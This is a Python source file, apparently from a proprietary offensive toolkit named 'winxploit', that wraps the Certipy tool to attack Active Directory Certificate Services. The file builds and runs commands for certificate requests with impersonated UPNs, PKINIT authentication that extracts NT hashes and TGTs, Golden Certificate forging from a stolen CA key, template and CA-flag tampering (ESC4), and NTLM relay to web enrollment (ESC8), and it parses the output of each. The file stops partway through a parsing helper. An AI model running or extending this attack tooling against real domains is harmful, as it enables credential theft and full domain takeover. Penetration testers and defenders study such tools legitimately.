"""
winxploit.modules.ad.adcs.certipy_wrapper - Certipy Tool Wrapper
=================================================================

Utility class that wraps the `Certipy <https://github.com/ly4k/Certipy>`_
tool for Active Directory Certificate Services (AD CS) enumeration and
exploitation.  This is **not** a BaseModule -- it is a helper consumed by
the ESC and enumerator modules.

Certipy is the de-facto standard tool for ADCS auditing.  This wrapper
handles:

* Building correct command-line invocations for every Certipy sub-command
  (``find``, ``req``, ``auth``, ``forge``, ``ca``, ``relay``, ``template``).
* Normalising authentication parameters (password, NTLM hash, Kerberos
  ticket).
* Parsing structured JSON/text output into Python dicts.
* Providing fallback parsing when Certipy output format changes between
  versions.

**Thread-safety**: instances are *not* thread-safe.  Create one wrapper
per concurrent operation.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import os
import re
import shlex
from dataclasses import dataclass, field
from datetime import UTC, datetime
from typing import Any

from winxploit.utils.locale import sanitize_command_arg

# Optional: cryptography library for PFX validation
try:
    from cryptography.hazmat.primitives.serialization import pkcs12
    from cryptography.hazmat.primitives.asymmetric import rsa, ec
    _HAS_CRYPTOGRAPHY = True
except ImportError:
    _HAS_CRYPTOGRAPHY = False

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_CERTIPY_BIN = "certipy"

# Common Certipy exit codes
_EXIT_OK = 0
_EXIT_AUTH_FAILURE = 1
_EXIT_NOT_FOUND = 2

# Regex patterns for parsing Certipy text output
_RE_CA_LINE = re.compile(
    r"^\s*CA Name\s*:\s*(.+)$", re.MULTILINE
)
_RE_TEMPLATE_LINE = re.compile(
    r"^\s*Template Name\s*:\s*(.+)$", re.MULTILINE
)
_RE_VULN_LINE = re.compile(
    r"^\s*\[!\]\s*Vulnerabilities\s*$", re.MULTILINE
)
_RE_ESC_TAG = re.compile(
    r"ESC(\d+)", re.IGNORECASE
)
_RE_CERT_HASH = re.compile(
    r"Certificate\s+(?:Thumbprint|Hash)\s*:\s*([0-9a-fA-F]+)"
)
_RE_NT_HASH = re.compile(
    r"Got\s+(?:NT\s+)?hash\s+for\s+'?([^']+)'?\s*:\s*([0-9a-fA-F]{32})",
    re.IGNORECASE,
)
_RE_PFX_PATH = re.compile(
    r"(?:Saved|Written|Certificate)\s+.*?(?:to|file)\s+'?([^\s']+\.pfx)'?",
    re.IGNORECASE,
)
_RE_CCACHE_PATH = re.compile(
    r"(?:Saved|Written|Ticket)\s+.*?(?:to|file)\s+'?([^\s']+\.ccache)'?",
    re.IGNORECASE,
)
_RE_ERROR_MSG = re.compile(
    r"\[-\]\s*(.*)", re.MULTILINE
)

# Fallback regex patterns for newer Certipy output formats (v4.x+)
# Newer versions may use different key names or formatting
_RE_CA_LINE_V2 = re.compile(
    r"^\s*(?:Certificate Authority|CA)\s*:\s*(.+)$", re.MULTILINE
)
_RE_TEMPLATE_LINE_V2 = re.compile(
    r"^\s*(?:Template|Certificate Template)\s*:\s*(.+)$", re.MULTILINE
)
_RE_NT_HASH_V2 = re.compile(
    r"(?:NT[- ]?Hash|NTLM)\s*(?:for\s+)?'?([^':]+)'?\s*:\s*([0-9a-fA-F]{32})",
    re.IGNORECASE,
)
_RE_PFX_PATH_V2 = re.compile(
    r"(?:PFX|PKCS#?12|Certificate)\s+(?:saved|stored|written)\s+(?:to|at|in)\s+'?([^\s']+\.pfx)'?",
    re.IGNORECASE,
)
_RE_CCACHE_PATH_V2 = re.compile(
    r"(?:TGT|ccache|credential\s+cache)\s+(?:saved|stored|written)\s+(?:to|at|in)\s+'?([^\s']+\.ccache)'?",
    re.IGNORECASE,
)

# Certipy version extraction pattern
_RE_VERSION = re.compile(r"(?:certipy|version)\s*[:\s]*v?(\d+\.\d+(?:\.\d+)?)", re.IGNORECASE)

# Minimum supported Certipy version
_MIN_CERTIPY_VERSION = (4, 0, 0)


# ---------------------------------------------------------------------------
# Data classes for structured Certipy results
# ---------------------------------------------------------------------------


@dataclass(slots=True)
class CertificateAuthority:
    """Represents a Certificate Authority discovered during enumeration."""

    ca_name: str = ""
    dns_name: str = ""
    certificate_subject: str = ""
    certificate_serial: str = ""
    certificate_validity_start: str = ""
    certificate_validity_end: str = ""
    web_enrollment: str = ""
    user_specified_san: str = ""
    request_disposition: str = ""
    enforce_encryption_for_requests: str = ""
    ca_type: str = ""  # "Enterprise CA" or "Standalone CA"
    permissions: dict[str, Any] = field(default_factory=dict)
    vulnerabilities: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertificateTemplate:
    """Represents a certificate template discovered during enumeration."""

    template_name: str = ""
    display_name: str = ""
    enabled: bool = True
    client_authentication: bool = False
    enrollee_supplies_subject: bool = False
    any_purpose: bool = False
    extended_key_usage: list[str] = field(default_factory=list)
    enrollment_permissions: dict[str, Any] = field(default_factory=dict)
    write_permissions: dict[str, Any] = field(default_factory=dict)
    enrollment_agent: bool = False
    requires_manager_approval: bool = False
    authorized_signatures_required: int = 0
    no_security_extension: bool = False
    schema_version: int = 1
    validity_period: str = ""
    renewal_period: str = ""
    minimum_key_size: int = 2048
    auto_enrollment: bool = False
    vulnerabilities: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyFindResult:
    """Aggregated result of a ``certipy find`` operation."""

    cas: list[CertificateAuthority] = field(default_factory=list)
    templates: list[CertificateTemplate] = field(default_factory=list)
    vulnerable_templates: list[CertificateTemplate] = field(default_factory=list)
    raw_json: dict[str, Any] = field(default_factory=dict)
    raw_text: str = ""
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyReqResult:
    """Result of a ``certipy req`` (certificate request) operation."""

    success: bool = False
    pfx_path: str = ""
    certificate_thumbprint: str = ""
    subject: str = ""
    raw_output: str = ""
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyAuthResult:
    """Result of a ``certipy auth`` (PKINIT authentication) operation."""

    success: bool = False
    nt_hash: str = ""
    username: str = ""
    ccache_path: str = ""
    tgt_obtained: bool = False
    raw_output: str = ""
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyForgeResult:
    """Result of a ``certipy forge`` (Golden Certificate) operation."""

    success: bool = False
    pfx_path: str = ""
    forged_for: str = ""
    raw_output: str = ""
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class PfxValidationResult:
    """Result of PFX certificate validation."""

    valid: bool = False
    key_size: int = 0
    key_type: str = ""
    subject: str = ""
    issuer: str = ""
    not_before: str = ""
    not_after: str = ""
    expired: bool = False
    weak_key: bool = False
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyVersionInfo:
    """Certipy version information."""

    available: bool = False
    version_string: str = ""
    major: int = 0
    minor: int = 0
    patch: int = 0
    meets_minimum: bool = False
    errors: list[str] = field(default_factory=list)


# ---------------------------------------------------------------------------
# CertipyWrapper
# ---------------------------------------------------------------------------


class CertipyWrapper:
    """Wraps the Certipy CLI tool for ADCS enumeration and exploitation.

    This utility class constructs Certipy command lines, executes them
    through the Winxploit session abstraction, and parses the resulting
    output into structured Python objects.

    Example::

        wrapper = CertipyWrapper(
            target="dc01.corp.local",
            domain="corp.local",
            username="lowpriv",
            password="Summer2024!",
        )
        find_result = await wrapper.find(session)
        for tpl in find_result.vulnerable_templates:
            print(f"Vulnerable: {tpl.template_name} -> {tpl.vulnerabilities}")
    """

    def __init__(
        self,
        target: str,
        domain: str,
        username: str,
        password: str | None = None,
        ntlm_hash: str | None = None,
        certipy_bin: str = _CERTIPY_BIN,
        ldap_port: int = 389,
        timeout: int = 120,
        debug: bool = False,
    ) -> None:
        self.target = target
        self.domain = domain
        self.username = username
        self.password = password
        self.ntlm_hash = ntlm_hash
        self.certipy_bin = certipy_bin
        self.ldap_port = ldap_port
        self.timeout = timeout
        self.debug = debug

    # ------------------------------------------------------------------
    # Authentication helpers
    # ------------------------------------------------------------------

    def _build_auth_args(self) -> list[str]:
        """Build the authentication portion of a Certipy command."""
        args: list[str] = []
        identity = f"{self.domain}/{self.username}"
        if self.password:
            identity += f":{self.password}"
        args.append(identity)
        args.extend(["-target", self.target])
        if self.ntlm_hash:
            normalized = self._normalize_hash(self.ntlm_hash)
            args.extend(["-hashes", normalized])
        return args

    @staticmethod
    def _normalize_hash(ntlm_hash: str) -> str:
        """Ensure NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    def _build_base_cmd(self, subcommand: str) -> list[str]:
        """Construct the base command list for a Certipy sub-command."""
        cmd = [self.certipy_bin, subcommand]
        cmd.extend(self._build_auth_args())
        if self.debug:
            cmd.append("-debug")
        return cmd

    @staticmethod
    def _cmd_to_string(cmd: list[str]) -> str:
        """Convert a command list to a shell-safe string."""
        return " ".join(shlex.quote(c) for c in cmd)

    # ------------------------------------------------------------------
    # Session execution helper
    # ------------------------------------------------------------------

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command via the session and return (stdout, stderr, rc)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    # ==================================================================
    # check_version -- Validate Certipy installation and version
    # ==================================================================

    async def check_version(
        self, session: Any,
    ) -> CertipyVersionInfo:
        """Validate that Certipy is installed and meets the minimum version.

        Parses the output of ``certipy version`` (or ``certipy --version``)
        to determine the installed version.  Falls back to checking the
        Python import if the CLI command is unavailable.

        Args:
            session: Active Winxploit session.

        Returns:
            A :class:`CertipyVersionInfo` with version details and
            whether the minimum version requirement is met.
        """
        info = CertipyVersionInfo()

        # Try 'certipy version' first, then 'certipy --version'
        for version_cmd in [
            f"{self.certipy_bin} version",
            f"{self.certipy_bin} --version",
            f"{self.certipy_bin} -v",
        ]:
            try:
                stdout, stderr, rc = await self._exec(session, version_cmd)
                combined = (stdout + "\n" + stderr).strip()
                if combined:
                    match = _RE_VERSION.search(combined)
                    if match:
                        info.version_string = match.group(1)
                        parts = info.version_string.split(".")
                        info.major = int(parts[0]) if len(parts) > 0 else 0
                        info.minor = int(parts[1]) if len(parts) > 1 else 0
                        info.patch = int(parts[2]) if len(parts) > 2 else 0
                        info.available = True
                        info.meets_minimum = (
                            (info.major, info.minor, info.patch) >= _MIN_CERTIPY_VERSION
                        )
                        return info
            except Exception:
                continue

        # Fallback: try to detect certipy via Python import version
        try:
            detect_cmd = (
                "python3 -c \"import certipy; "
                "print(getattr(certipy, '__version__', 'unknown'))\""
            )
            stdout, stderr, rc = await self._exec(session, detect_cmd)
            version_str = stdout.strip()
            if version_str and version_str != "unknown":
                match = re.match(r"v?(\d+\.\d+(?:\.\d+)?)", version_str)
                if match:
                    info.version_string = match.group(1)
                    parts = info.version_string.split(".")
                    info.major = int(parts[0]) if len(parts) > 0 else 0
                    info.minor = int(parts[1]) if len(parts) > 1 else 0
                    info.patch = int(parts[2]) if len(parts) > 2 else 0
                    info.available = True
                    info.meets_minimum = (
                        (info.major, info.minor, info.patch) >= _MIN_CERTIPY_VERSION
                    )
                    return info
        except Exception:
            pass

        info.errors.append(
            f"Certipy not found or version could not be determined "
            f"(binary: {self.certipy_bin})"
        )
        return info

    # ==================================================================
    # validate_pfx -- Verify a PFX certificate file
    # ==================================================================

    @staticmethod
    def validate_pfx(
        pfx_path: str,
        password: bytes | None = None,
        min_key_size: int = 2048,
    ) -> PfxValidationResult:
        """Validate a PFX (PKCS#12) file for correctness and security.

        Checks that the file exists, is valid PKCS#12 format, has a key
        length of at least *min_key_size* bits, and that the certificate
        is not expired.

        Uses the ``cryptography`` library if available; otherwise returns
        a basic file-existence check with a warning.

        Args:
            pfx_path:     Path to the PFX file.
            password:     Password for the PFX file (``None`` for no password).
            min_key_size: Minimum acceptable RSA key size in bits.

        Returns:
            A :class:`PfxValidationResult` with validation details.
        """
        result = PfxValidationResult()

        # Check file existence
        if not os.path.isfile(pfx_path):
            result.errors.append(f"PFX file does not exist: {pfx_path}")
            return result

        # Check file is non-empty
        file_size = os.path.getsize(pfx_path)
        if file_size == 0:
            result.errors.append(f"PFX file is empty: {pfx_path}")
            return result

        if not _HAS_CRYPTOGRAPHY:
            # Without cryptography library, we can only verify the file exists
            # and has a reasonable size for a PFX file
            result.errors.append(
                "cryptography library not available; "
                "PFX validation limited to file existence check"
            )
            if file_size > 50:  # Minimal reasonable PFX size
                result.valid = True
            return result

        # Full validation with cryptography library
        try:
            with open(pfx_path, "rb") as fh:
                pfx_data = fh.read()

            private_key, certificate, _chain = pkcs12.load_key_and_certificates(
                pfx_data, password
            )

            if certificate is None:
                result.errors.append("PFX contains no certificate")
                return result

            # Extract subject and issuer
            result.subject = certificate.subject.rfc4514_string()
            result.issuer = certificate.issuer.rfc4514_string()
            result.not_before = certificate.not_valid_before_utc.isoformat()
            result.not_after = certificate.not_valid_after_utc.isoformat()

            # Check expiry
            now = datetime.now(UTC)
            if now > certificate.not_valid_after_utc:
                result.expired = True
                result.errors.append(
                    f"Certificate expired on {result.not_after}"
                )
            if now < certificate.not_valid_before_utc:
                result.errors.append(
                    f"Certificate not yet valid (valid from {result.not_before})"
                )

            # Check key size
            if private_key is not None:
                if isinstance(private_key, rsa.RSAPrivateKey):
                    result.key_size = private_key.key_size
                    result.key_type = "RSA"
                elif isinstance(private_key, ec.EllipticCurvePrivateKey):
                    result.key_size = private_key.key_size
                    result.key_type = "EC"
                else:
                    result.key_size = getattr(private_key, "key_size", 0)
                    result.key_type = type(private_key).__name__

                if result.key_type == "RSA" and result.key_size < min_key_size:
                    result.weak_key = True
                    result.errors.append(
                        f"RSA key size {result.key_size} bits is below "
                        f"minimum {min_key_size} bits"
                    )
            else:
                result.errors.append("PFX contains no private key")

            # Valid if no critical errors
            result.valid = not result.expired and not result.weak_key

        except ValueError as exc:
            result.errors.append(f"Invalid PKCS#12 format: {exc}")
        except Exception as exc:
            result.errors.append(f"PFX validation error: {exc}")

        return result

    # ==================================================================
    # detect_ca_type -- Distinguish Enterprise CA vs Standalone CA
    # ==================================================================

    async def detect_ca_type(
        self, session: Any,
    ) -> dict[str, str]:
        """Detect whether each CA is an Enterprise CA or Standalone CA.

        Queries the ``CN=Enrollment Services,CN=Public Key Services,
        CN=Services,CN=Configuration`` container via LDAP to inspect the
        ``flags`` attribute on each CA enrollment object.

        A ``flags`` value with bit 0x1 set indicates an Enterprise CA;
        otherwise it is a Standalone CA.

        Args:
            session: Active Winxploit session.

        Returns:
            A dictionary mapping CA names to their type string
            (``"Enterprise CA"`` or ``"Standalone CA"``).
        """
        ca_types: dict[str, str] = {}

        # Build LDAP search base from domain
        domain_parts = self.domain.split(".")
        dc_components = ",".join(f"DC={part}" for part in domain_parts)
        search_base = (
            f"CN=Enrollment Services,CN=Public Key Services,"
            f"CN=Services,CN=Configuration,{dc_components}"
        )

        # Use ldapsearch via session to query enrollment services
        # Sanitize inputs that are interpolated into shell commands
        safe_target = sanitize_command_arg(self.target)
        safe_domain = sanitize_command_arg(self.domain)
        safe_username = sanitize_command_arg(self.username)
        safe_password = sanitize_command_arg(self.password or "")
        safe_search_base = sanitize_command_arg(search_base)
        ldap_cmd = (
            f"ldapsearch -x -H ldap://{safe_target}:{self.ldap_port} "
            f"-D {shlex.quote(safe_domain + chr(92) + safe_username)} "
            f"-w {shlex.quote(safe_password)} "
            f"-b {shlex.quote(safe_search_base)} "
            f"{shlex.quote('(objectClass=pKIEnrollmentService)')} "
            f"cn flags"
        )

        try:
            stdout, stderr, rc = await self._exec(session, ldap_cmd)
            combined = stdout + "\n" + stderr

            # Parse ldapsearch output for CN and flags
            current_cn: str | None = None
            for line in combined.splitlines():
                line = line.strip()
                cn_match = re.match(r"^cn:\s*(.+)$", line, re.IGNORECASE)
                if cn_match:
                    current_cn = cn_match.group(1).strip()
                    continue
                flags_match = re.match(r"^flags:\s*(\d+)", line, re.IGNORECASE)
                if flags_match and current_cn:
                    flags_val = int(flags_match.group(1))
                    if flags_val & 0x1:
                        ca_types[current_cn] = "Enterprise CA"
                    else:
                        ca_types[current_cn] = "Standalone CA"
                    current_cn = None

        except Exception:
            # If ldapsearch fails, try PowerShell ADSI query as fallback
            try:
                ps_cmd = (
                    "powershell -NoProfile -Command \""
                    "$config = [ADSI]'LDAP://RootDSE';"
                    "$base = 'CN=Enrollment Services,CN=Public Key Services,"
                    "CN=Services,' + $config.configurationNamingContext;"
                    "$searcher = New-Object DirectoryServices.DirectorySearcher;"
                    "$searcher.SearchRoot = [ADSI]('LDAP://' + $base);"
                    "$searcher.Filter = '(objectClass=pKIEnrollmentService)';"
                    "$searcher.PropertiesToLoad.AddRange(@('cn','flags'));"
                    "foreach($r in $searcher.FindAll()){"
                    "$cn = $r.Properties['cn'][0];"
                    "$fl = $r.Properties['flags'][0];"
                    "Write-Output \\\"$cn|$fl\\\"}\""
                )
                stdout, stderr, rc = await self._exec(session, ps_cmd)
                for line in stdout.splitlines():
                    parts = line.strip().split("|")
                    if len(parts) == 2:
                        ca_cn = parts[0].strip()
                        try:
                            flags_val = int(parts[1].strip())
                            if flags_val & 0x1:
                                ca_types[ca_cn] = "Enterprise CA"
                            else:
                                ca_types[ca_cn] = "Standalone CA"
                        except ValueError:
                            pass
            except Exception:
                pass

        return ca_types

    # ==================================================================
    # find -- Enumerate CAs, templates, and vulnerabilities
    # ==================================================================

    async def find(
        self,
        session: Any,
        *,
        vulnerable: bool = True,
        json_output: bool = True,
        stdout_output: bool = False,
        old_bloodhound: bool = False,
        scheme: str = "ldaps",
    ) -> CertipyFindResult:
        """Run ``certipy find`` to enumerate the ADCS environment.

        Args:
            session:         Active Winxploit session.
            vulnerable:      Only show vulnerable templates (``-vulnerable``).
            json_output:     Request JSON output (``-json``).
            stdout_output:   Request stdout output (``-stdout``).
            old_bloodhound:  Use old BloodHound format.
            scheme:          LDAP scheme (``ldap`` or ``ldaps``).

        Returns:
            A :class:`CertipyFindResult` with parsed enumeration data.
        """
        cmd = self._build_base_cmd("find")
        if vulnerable:
            cmd.append("-vulnerable")
        if json_output:
            cmd.append("-json")
        if stdout_output:
            cmd.append("-stdout")
        if old_bloodhound:
            cmd.append("-old-bloodhound")
        cmd.extend(["-scheme", scheme])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyFindResult(raw_text=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Try JSON parsing first
        if json_output:
            parsed = self._try_parse_json(stdout)
            if parsed:
                result.raw_json = parsed
                result.cas = self._extract_cas_from_json(parsed)
                result.templates = self._extract_templates_from_json(parsed)
                result.vulnerable_templates = [
                    t for t in result.templates if t.vulnerabilities
                ]
                return result

        # Fallback to text parsing
        result.cas = self._extract_cas_from_text(stdout)
        result.templates = self._extract_templates_from_text(stdout)
        result.vulnerable_templates = [
            t for t in result.templates if t.vulnerabilities
        ]
        return result

    # ==================================================================
    # req -- Request a certificate
    # ==================================================================

    async def req(
        self,
        session: Any,
        *,
        ca: str,
        template: str,
        upn: str | None = None,
        dns: str | None = None,
        subject: str | None = None,
        alt: str | None = None,
        on_behalf_of: str | None = None,
        pfx: str | None = None,
        retrieve: int | None = None,
        key_size: int = 2048,
        scheme: str = "ldaps",
    ) -> CertipyReqResult:
        """Run ``certipy req`` to request a certificate from a CA.

        Args:
            session:      Active Winxploit session.
            ca:           Certificate Authority name.
            template:     Certificate template name.
            upn:          User Principal Name for SAN.
            dns:          DNS name for SAN.
            subject:      Subject for the certificate.
            alt:          Alternative name.
            on_behalf_of: Request on behalf of another user (enrollment agent).
            pfx:          Path to PFX file (for enrollment agent).
            retrieve:     Request ID to retrieve (for pending requests).
            key_size:     RSA key size.
            scheme:       LDAP scheme.

        Returns:
            A :class:`CertipyReqResult` with the request outcome.
        """
        cmd = self._build_base_cmd("req")
        cmd.extend(["-ca", ca])
        cmd.extend(["-template", template])
        cmd.extend(["-dc-ip", self.target])
        cmd.extend(["-scheme", scheme])
        cmd.extend(["-key-size", str(key_size)])

        if upn:
            cmd.extend(["-upn", upn])
        if dns:
            cmd.extend(["-dns", dns])
        if subject:
            cmd.extend(["-subject", subject])
        if alt:
            cmd.extend(["-alt", alt])
        if on_behalf_of:
            cmd.extend(["-on-behalf-of", on_behalf_of])
        if pfx:
            cmd.extend(["-pfx", pfx])
        if retrieve is not None:
            cmd.extend(["-retrieve", str(retrieve)])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyReqResult(raw_output=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Parse PFX path
        pfx_match = _RE_PFX_PATH.search(combined)
        if pfx_match:
            result.pfx_path = pfx_match.group(1)
            result.success = True

        # Parse certificate thumbprint
        thumb_match = _RE_CERT_HASH.search(combined)
        if thumb_match:
            result.certificate_thumbprint = thumb_match.group(1)

        # Detect success from output text
        if not result.success:
            success_indicators = [
                "successfully requested",
                "got certificate",
                "certificate written",
                "saved to",
            ]
            lower = combined.lower()
            result.success = any(ind in lower for ind in success_indicators)

        return result

    # ==================================================================
    # auth -- Authenticate with a certificate (PKINIT)
    # ==================================================================

    async def auth(
        self,
        session: Any,
        *,
        pfx: str,
        username: str | None = None,
        domain: str | None = None,
        dc_ip: str | None = None,
        ldap_shell: bool = False,
    ) -> CertipyAuthResult:
        """Run ``certipy auth`` to obtain a TGT and/or NT hash via PKINIT.

        Args:
            session:     Active Winxploit session.
            pfx:         Path to PFX certificate file.
            username:    Target username (override embedded UPN).
            domain:      Target domain (override embedded domain).
            dc_ip:       Domain Controller IP.
            ldap_shell:  Open an LDAP shell instead of extracting hash.

        Returns:
            A :class:`CertipyAuthResult` with the authentication outcome.
        """
        cmd = [self.certipy_bin, "auth", "-pfx", pfx]
        if username:
            cmd.extend(["-username", username])
        if domain:
            cmd.extend(["-domain", domain])
        dc = dc_ip or self.target
        cmd.extend(["-dc-ip", dc])
        if ldap_shell:
            cmd.append("-ldap-shell")
        if self.debug:
            cmd.append("-debug")

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyAuthResult(raw_output=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Parse NT hash
        hash_match = _RE_NT_HASH.search(combined)
        if hash_match:
            result.username = hash_match.group(1).strip()
            result.nt_hash = hash_match.group(2).strip()
            result.success = True

        # Parse ccache path
        ccache_match = _RE_CCACHE_PATH.search(combined)
        if ccache_match:
            result.ccache_path = ccache_match.group(1)
            result.tgt_obtained = True
            result.success = True

        # Detect success from output text
        if not result.success:
            success_indicators = [
                "got hash",
                "using principal",
                "saved credential cache",
            ]
            lower = combined.lower()
            result.success = any(ind in lower for ind in success_indicators)

        return result

    # ==================================================================
    # forge -- Forge a certificate (Golden Certificate attack)
    # ==================================================================

    async def forge(
        self,
        session: Any,
        *,
        ca_pfx: str,
        upn: str | None = None,
        dns: str | None = None,
        subject: str | None = None,
        issuer: str | None = None,
        serial: str | None = None,
        crl: str | None = None,
        out: str | None = None,
    ) -> CertipyForgeResult:
        """Run ``certipy forge`` to create a forged certificate.

        This is the *Golden Certificate* attack -- it uses a stolen CA
        private key (PKCS#12) to sign arbitrary certificates.

        Args:
            session:  Active Winxploit session.
            ca_pfx:   Path to the CA's PKCS#12 (.pfx) file.
            upn:      UPN for the forged certificate.
            dns:      DNS name for the forged certificate.
            subject:  Subject DN for the forged certificate.
            issuer:   Issuer DN (defaults to the CA's subject).
            serial:   Certificate serial number (defaults to random).
            crl:      CRL distribution point.
            out:      Output PFX file path.

        Returns:
            A :class:`CertipyForgeResult` with the forge outcome.
        """
        cmd = [self.certipy_bin, "forge", "-ca-pfx", ca_pfx]
        if upn:
            cmd.extend(["-upn", upn])
        if dns:
            cmd.extend(["-dns", dns])
        if subject:
            cmd.extend(["-subject", subject])
        if issuer:
            cmd.extend(["-issuer", issuer])
        if serial:
            cmd.extend(["-serial", serial])
        if crl:
            cmd.extend(["-crl", crl])
        if out:
            cmd.extend(["-out", out])
        if self.debug:
            cmd.append("-debug")

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyForgeResult(raw_output=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Parse output PFX path
        pfx_match = _RE_PFX_PATH.search(combined)
        if pfx_match:
            result.pfx_path = pfx_match.group(1)
            result.success = True

        if upn:
            result.forged_for = upn
        elif subject:
            result.forged_for = subject

        return result

    # ==================================================================
    # ca -- CA management operations
    # ==================================================================

    async def ca_add_officer(
        self,
        session: Any,
        *,
        ca: str,
        officer: str | None = None,
    ) -> tuple[bool, str]:
        """Add an officer (ManageCertificates) to a CA.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.append("-add-officer")
        if officer:
            cmd.extend(["-officer", officer])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def ca_enable_flag(
        self,
        session: Any,
        *,
        ca: str,
        flag: str = "EDITF_ATTRIBUTESUBJECTALTNAME2",
    ) -> tuple[bool, str]:
        """Enable a configuration flag on a CA.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.extend(["-enable-flag", flag])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def ca_disable_flag(
        self,
        session: Any,
        *,
        ca: str,
        flag: str = "EDITF_ATTRIBUTESUBJECTALTNAME2",
    ) -> tuple[bool, str]:
        """Disable a configuration flag on a CA (for cleanup).

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.extend(["-disable-flag", flag])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def ca_issue_request(
        self,
        session: Any,
        *,
        ca: str,
        request_id: int,
    ) -> tuple[bool, str]:
        """Issue (approve) a pending certificate request.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.extend(["-issue-request", str(request_id)])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    # ==================================================================
    # template -- Template modification operations
    # ==================================================================

    async def template_modify(
        self,
        session: Any,
        *,
        template: str,
        save_old: bool = True,
        configuration: str | None = None,
    ) -> tuple[bool, str]:
        """Modify a certificate template to make it vulnerable (ESC4 path).

        Args:
            session:        Active session.
            template:       Template name to modify.
            save_old:       Save the original configuration for rollback.
            configuration:  JSON configuration string for the template.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("template")
        cmd.extend(["-template", template])
        cmd.extend(["-dc-ip", self.target])
        if save_old:
            cmd.append("-save-old")
        if configuration:
            cmd.extend(["-configuration", configuration])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def template_restore(
        self,
        session: Any,
        *,
        template: str,
        configuration: str,
    ) -> tuple[bool, str]:
        """Restore a template from a saved configuration (cleanup).

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("template")
        cmd.extend(["-template", template])
        cmd.extend(["-configuration", configuration])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    # ==================================================================
    # relay -- NTLM relay to ADCS endpoints (ESC8 / ESC11)
    # ==================================================================

    async def relay_start(
        self,
        session: Any,
        *,
        ca: str,
        template: str = "DomainController",
        target_ip: str | None = None,
        port: int = 80,
    ) -> tuple[bool, str]:
        """Start Certipy's NTLM relay server targeting an ADCS endpoint.

        This starts the relay listener in the background.  Coercion of the
        target must be performed separately.

        Returns:
            Tuple of (success, raw_output).
        """
        target = target_ip or self.target
        cmd = [
            self.certipy_bin, "relay",
            "-ca", ca,
            "-template", template,
            "-target", f"http://{target}:{port}/certsrv/certfnsh.asp",
        ]
        if self.debug:
            cmd.append("-debug")

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = "relay" in combined.lower() or rc == 0
        return success, combined

    # ==================================================================
    # Output parsing helpers
    # ==================================================================

    @staticmethod
    def _try_parse_json(text: str) -> dict[str, Any] | None:
        """Attempt to parse Certipy JSON output from mixed stdout."""
        # Certipy may embed JSON in stdout with extra text around it
